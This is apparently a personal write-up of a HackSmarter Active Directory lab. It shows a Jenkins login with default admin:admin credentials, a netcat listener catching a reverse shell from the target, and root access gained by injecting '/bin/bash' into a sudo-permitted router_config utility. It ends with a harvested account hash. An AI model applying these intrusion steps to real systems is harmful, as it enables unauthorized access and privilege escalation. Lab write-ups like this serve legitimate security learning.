# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/44957585-a851-4728-858e-6916c2ef34c0/take/22-initial-foothold-into-the-network
- OS: 
- Tags: AD 

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.

![](assets/Pasted%20image%2020261231220154.png)

%%DOMAIN=
IP=
USER=
PASS=%%

## Enumeration 

#### Nmap

```
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```

#### Web Jenkins (admin:admin)
![](assets/Pasted%20image%2020261231213314.png)

#### Search "jenkins reverse console script" from google, and we can get some code about the revese shell

![](assets/Pasted%20image%2020261231215830.png)
## Initial Access and escalation

```
└─$ nc -lvnp 8443
listening on [any] 8443 ...
connect to [10.200.150.23] from (UNKNOWN) [10.1.242.197] 60084
whoami
jenkins
python3 -c 'import pty;pty.spawn("/bin/bash")' || python -c 'import pty;pty.spawn("/bin/bash")'
j
enkins@ip-10-1-242-197:~$ 
jenkins@ip-10-1-242-197:~$ sudo -l
sudo -l
Matching Defaults entries for jenkins on ip-10-1-242-197:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User jenkins may run the following commands on ip-10-1-242-197:
    (ALL) NOPASSWD: /usr/bin/router_config
jenkins@ip-10-1-242-197:~$ /usr/bin/router_config -h
/usr/bin/router_config -h
Welcome to Router Configuration Utility v1.2
Applying configuration...
Applying config from -h
sh: 1: -h: not found
Configuration applied successfully!
jenkins@ip-10-1-242-197:~$ sudo /usr/bin/router_config '/bin/bash'
sudo /usr/bin/router_config '/bin/bash'
Welcome to Router Configuration Utility v1.2
Applying configuration...
Applying config from /bin/bash
root@ip-10-1-242-197:/var/lib/jenkins# whoami
whoami
root
root@ip-10-1-242-197:/var/lib/jenkins# 

```

#### I skipped part of it, and start from here. 
![](assets/Pasted%20image%2020261231223128.png)

```
SERVICE PRINCIPAL : Brandon_Boyd/
AES-256 HASH : f9754c5288b844eb86054695b2c12b93716f57c41d26325c1a994e12bbbeff52
```

#### I don't choose to finish this lab. I think it's out of the scope

%%
DOMAIN=anomaly.hsm
IP=10.1.170.236
USER=Brandon_Boyd
PASS=
HASH='f9754c5288b844eb86054695b2c12b93716f57c41d26325c1a994e12bbbeff52'
%%
## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References